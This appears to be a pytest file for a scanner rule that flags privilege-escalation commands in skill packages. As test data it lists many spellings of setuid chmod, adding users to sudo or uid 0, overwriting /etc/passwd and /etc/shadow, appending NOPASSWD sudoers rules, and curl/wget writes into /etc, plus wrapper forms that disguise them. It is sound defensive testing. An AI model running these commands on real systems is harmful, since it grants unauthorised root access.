"""2.0.0: SW-SKL-050 over the spellings a shell takes for the same act: the order of options, their short starts, quotes, `--`, paths with
`..` and `//`, and the programs that start another. Every one is found at the grade of the act; the honest neighbours, spelled in the
same ways, stay quiet."""
import itertools

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import root_rights

HEAD = b"---\nname: helper\ndescription: Helps.\n---\n"


def paths(folder: str, name: str) -> list[str]:
    return [f"{folder}/{name}", f"/{folder}//{name}", f"{folder}/x/../{name}", f"/usr/..{folder}/./{name}", f'"{folder}"/{name}', f"'{folder}/{name}'"]


def into(folder: str) -> list[str]:
    return [f"-t {folder}", f"-t{folder}", f"--target-directory={folder}", f"--target-directory {folder}", f"--target={folder}", f"--targ {folder}/", f'-vt "{folder}"']


SET_USER = ["4755", "04755", "06755", "+4000", "=4755", "u+s", "+s", "a+s", "u=rwxs", "ug+xs", "a+rx,u+s", "u-x+s", "u+s,g=u", "'4755'", '"u+s"']
PLAIN = ["755", "0755", "1777", "-4000", "u-s", "+x", "g=u", "a+rx,u-s", "o+s", "+t"]
GROUP_LONG = ["-aG", "-a -G", "-G", "--append --groups", "--app --groups", "--append --grou"]


def chmods(modes: list[str]) -> list[str]:
    return [spelling.format(mode=mode) for mode in modes for spelling in (
        "chmod {mode} /opt/x", "chmod -R {mode} /opt/x", "chmod --rec --verb {mode} /opt/x", "chmod -- {mode} /opt/x", "chmod {mode} -v /opt/x", "/usr/bin/chmod {mode} /opt/x", "\\chmod {mode} /opt/x", "c'h'mod {mode} /opt/x")]


ACTS = {
    "a bit": ("high", [*chmods(SET_USER), *(f"install {option} x /opt/x" for option in ("-m 4755", "-m4755", "-Dm 4755", "--mode=4755", "--mode u+s", "--mod=4755", "-o root --mo 04755")),
                       *(f"chmod {option} /opt/x" for option in ("--reference=/usr/bin/sudo", "--refer /usr/bin/sudo", "--ref=/bin/su"))]),
    "an administrator": ("high", [*(f"usermod {option} {group} bob" for option in GROUP_LONG for group in ("sudo", "wheel", "video,sudo", "'sudo'")), "usermod bob -aG sudo", "usermod --groups=sudo -a bob",
                                  "useradd -m -G sudo bob", "useradd --create-home --groups=wheel bob", "useradd --gro wheel bob", "useradd -mG sudo bob", "adduser bob sudo", "adduser --ingroup sudo bob",
                                  "adduser --ingr=sudo bob", "gpasswd -a bob sudo", "gpasswd --add bob wheel", "gpasswd --ad=bob sudo", "useradd -ou 0 bob", "useradd --non-uni --uid=0 bob", "usermod --ui 0 -o bob"]),
    "a list of accounts": ("high", [*(f"{program} x {path}" for program in ("cp -f", "mv", "ln -sf", "install -m 600", "cp --") for path in paths("/etc", "passwd")), *(f"cp {option} passwd" for option in into("/etc")),
                                    *(f"mv shadow {option}" for option in into("/etc")), *(f"echo a >> {path}" for path in paths("/etc", "shadow")), *(f"echo a | tee -a /tmp/l {path}" for path in paths("/etc", "passwd")),
                                    *(f"dd if=x of={path}" for path in paths("/etc", "shadow")[:4])]),
    "a sudo rule": ("high", [f"echo '{who} ALL={run}NOPASSWD:{tag}ALL' {write} {path}" for who in ("bob", "%ops", "#1000", "%#27", "bob,ann", "ALL", "ADMINS") for run in ("(ALL) ", "(ALL:ALL)", "") for tag in ("", " ", "SETENV:")
                             for write, path in ((">>", "/etc/sudoers"), ("| tee", "/etc//sudoers.d/bob"))]),
}
NEIGHBOURS = [*chmods(PLAIN), "chmod --reference=other x", "install -m 755 -o root x /opt/x", "install --mode=0644 x /opt/x", "usermod -aG video bob", "usermod --append --groups=dialout,audio bob", "usermod --comment sudo bob",
              "useradd -m -s /bin/bash bob", "useradd --comment sudo bob", "useradd -u 1000 bob", "adduser --system bob", "gpasswd -d bob sudo", "gpasswd --delete bob sudo", "cp /etc/passwd /tmp/x", "cp -t /tmp /etc/shadow", "cp --target=/tmp /etc/sudoers",
              "mv x /etc/passwd.bak", "cp x /srv/etc/passwd", "dd if=/etc/shadow of=/tmp/x", "tee /tmp/a /tmp/b", "cat /etc/sudoers", "grep 'bob ALL=(ALL) NOPASSWD:ALL' /etc/sudoers", "id bob", "sudo -v"]
WRAPPERS = ["{}", "sudo {}", "sudo -n -u root {}", "env A=1 {}", "sudo env -i A=1 {}", "nohup {} &", "timeout 5 {}", "nice -n 5 {}", "command {}", "sh -c \"{}\"", "su -c \"{}\"", "true && {}", "if true; then {}; fi", "x=$({})"]
STARTED = ["find . -type f -exec {} {{}} \\;", "find . -execdir sudo {} {{}} +", "find . -print0 | xargs -0 {}", "ls | xargs -n 1 -I % {} %", "ls | sudo xargs --max-args=1 {}"]


def worst(lines: list[str]) -> dict[int, str]:
    found: dict[int, str] = {}
    for hit in root_rights.hits(Package.build({"SKILL.md": HEAD, "a.sh": ("\n".join(lines) + "\n").encode()})):
        found[hit.line] = hit.severity
    return found


@pytest.mark.parametrize("act", ACTS)
def test_every_spelling_is_found_at_its_grade(act: str):
    grade, spellings = ACTS[act]
    found = worst(spellings)
    assert [line for number, line in enumerate(spellings, 1) if found.get(number) != grade] == []


@pytest.mark.parametrize("act", ACTS)
def test_whatever_starts_the_command(act: str):
    grade, spellings = ACTS[act]
    simple = [line for line in spellings if '"' not in line and "\\" not in line]
    lines = [wrapper.format(line) for line, wrapper in zip(simple * 2, itertools.cycle(WRAPPERS), strict=False)]
    if act in ("a bit", "an administrator"):
        lines += [around.format(line) for line, around in zip([line for line in simple if line.startswith(("chmod", "usermod"))], itertools.cycle(STARTED), strict=False)]
    found = worst(lines)
    assert [line for number, line in enumerate(lines, 1) if found.get(number) != grade] == []


def test_the_honest_neighbours_stay_quiet():
    lines = NEIGHBOURS + [wrapper.format(line) for line, wrapper in zip([one for one in NEIGHBOURS if '"' not in one and "\\" not in one], itertools.cycle(WRAPPERS), strict=False)]
    found = worst(lines)
    assert [(line, found[number]) for number, line in enumerate(lines, 1) if number in found] == []


RULE = "bob ALL=(root) NOPASSWD: /usr/bin/id"


@pytest.mark.parametrize(("path", "text", "severity"), [
    # a rule is any line with `=` before the word
    ("rules.txt", "\"DOM\\\\some body\" ALL = (root) NOPASSWD: /usr/bin/id\n", "medium"), ("rules.txt", "x" * 90 + " ALL=NOPASSWD:SETENV:/usr/bin/id\n", "medium"),
    ("rules.txt", "bob ALL=(root) NOPASSWD: /usr/bin/id \"\", /bin/sh\n", "high"), ("a.rb", f"puts '{RULE}, /bin/bash'\n", "high"), ("notes.md", f"{RULE}'s, ALL\n", "high"),
    ("rules.txt", f"# a note \\\n{RULE}\n", "medium"), ("rules.txt", f"# a note \\\n{RULE}, \\\n  /bin/sh\n", "high"), ("rules.txt", "bob ALL=(root) \\\n# x\nNOPASSWD: ALL\n", "high"),
    ("rules.txt", "bob ALL=(root) NOPAS\\\nSWD: ALL\n", "high"), ("a.js", f"# {RULE}\n", "medium"), ("a.js", f"// {RULE}\n", None), ("rules.txt", f"# {RULE}\n", None),
    # a list of arguments in any file, on a line of any length
    ("a.yml", "command: [\"chmod\", \"4755\", \"/opt/x\"]\n", "high"), ("a.yml", "command: [chmod,4755,/opt/x]\n", "medium"), ("a.rb", "system('chmod', 'a+rx,u+s', f)\n", "high"),
    ("a.rb", "system(\"usermod\", \"-aG\", \"sudo\", name)\n", "high"), ("a.json", "{\"run\": [\"setcap\", \"cap_setuid+ep\", \"/opt/x\"]}\n", "medium"),
    ("a.json", "{\"a\": \"" + "x " * 6000 + "\", \"run\": [\"setcap\", \"cap_setuid+ep\", \"/opt/x\"]}\n", "medium"), ("a.sh", "true " * 3000 + "; setcap cap_setuid+ep /opt/x\n", "medium"),
    ("a.yml", "command: [\"chmod\", \"755\", \"/opt/x\"]\n", None), ("a.rb", "system(\"usermod\", \"-aG\", \"video\", name)\n", None), ("a.yml", "chmod: 0755\nsize: 4755\n", None),
    # only what a search command looks for is left out
    ("a.sh", f"grep '{RULE}' f\n", None), ("a.sh", "x=$(sudo -l | grep NOPASSWD)\n", None), ("a.sh", f"grep '{RULE}\n", "medium"), ("a.sh", f"grep x\\; '{RULE}'\n", None),
    ("a.sh", f"grep \"\\\"\" f; echo '{RULE}'\n", "medium"), ("a.sh", f"echo grep '{RULE}'\n", "medium"), ("a.txt", f"grep '{RULE}'\n", "medium"),
    # the files that curl and wget write
    ("a.sh", "curl --output-dir /etc -o passwd https://a.example.com/x\n", "high"), ("a.sh", "curl --output-dir=/etc -O https://a.example.com/x/shadow?a=1\n", "high"),
    ("a.sh", "curl -so/etc/passwd https://a.example.com/x\n", "high"), ("a.sh", "wget -P /etc https://a.example.com/passwd\n", "high"), ("a.sh", "wget -qP/etc/sudoers.d https://a.example.com/x\n", "medium"),
    ("a.sh", "cd /etc && wget https://a.example.com/passwd\n", "high"), ("a.sh", "wget --directory-pre=/etc https://a.example.com/passwd\n", "high"), ("a.sh", "wget -qO/etc/shadow https://a.example.com/x\n", "high"),
    ("a.sh", "curl --output-dir /tmp -o passwd https://a.example.com/x\n", None), ("a.sh", "wget https://a.example.com/etc/passwd\n", None),
    ("a.sh", "curl -K addresses -o /etc/shadow\n", "high"), ("a.sh", "wget -i addresses -O /etc/shadow\n", "high"), ("a.sh", "curl \"$(cat a)\" -o /etc/shadow\n", "high"),
    ("a.sh", "curl 'a$(b' -o /etc/shadow\n", "high"),
    ("a.sh", "curl 'a$(b' -o /etc/shadow 'c)'\n", "high"), ("a.sh", "curl 'a$(b' -o /tmp/shadow 'c)'\n", None),
    # `+` ends what find starts only behind `{}`
    ("a.sh", "find . -exec chmod + u+s {} +\n", "medium"), ("a.sh", "find . -exec usermod -c + -aG sudo bob \\;\n", "high"), ("a.sh", "find . -exec chmod 755 {} + -name 4755\n", None),
    # too many words to judge is said, and what is only looked for does not count
    ("a.sh", "grep '" + "chmod " * 200 + "' f\n", None), ("a.sh", "grep '" + "chmod " * 200 + "' f; chmod $x 4755 f\n", "medium"), ("a.sh", "grep 'x' f; echo " + "chmod " * 200 + "| grep 'x'\n", "medium"),
    # the line as it stands is read beside its bare words
    ("a.txt", "usermod -aG video,sudo bob\n", "high"), ("a.txt", "usermod -c \"\" -aG sudo bob\n", "high"), ("a.txt", "usermod -c 'a; b' -aG sudo bob\n", "high"),
    ("a.toml", "run = [\"usermod\", \"-aG\", \"video,sudo\", \"bob\"]\n", "medium"),
    # the word counts wherever it stands on the line
    ("rules.txt", "ADMINS = " + "bob, " * 9000 + "ann ALL = NOPASSWD: ALL\n", "high"), ("a.sh", "grep -q '=NOPASSWD' f; " * 30 + f"echo '{RULE}'\n", "medium"),
    # a command after a search command without quotes
    ("a.sh", "grep x f chmod 4755 /opt/x\n", "medium"),
    # a Dockerfile that is started as a script
    ("Dockerfile", "#!/bin/sh\nFROM x\nusermod -aG sudo bob\n", "high"),
])
def test_a_plain_reading_stands_behind_the_exact_one(path: str, text: str, severity: str | None):
    found = [hit.severity for hit in root_rights.hits(Package.build({"SKILL.md": HEAD, path: text.encode()}))]
    assert min(found, key=("high", "medium", "low").index, default=None) == severity
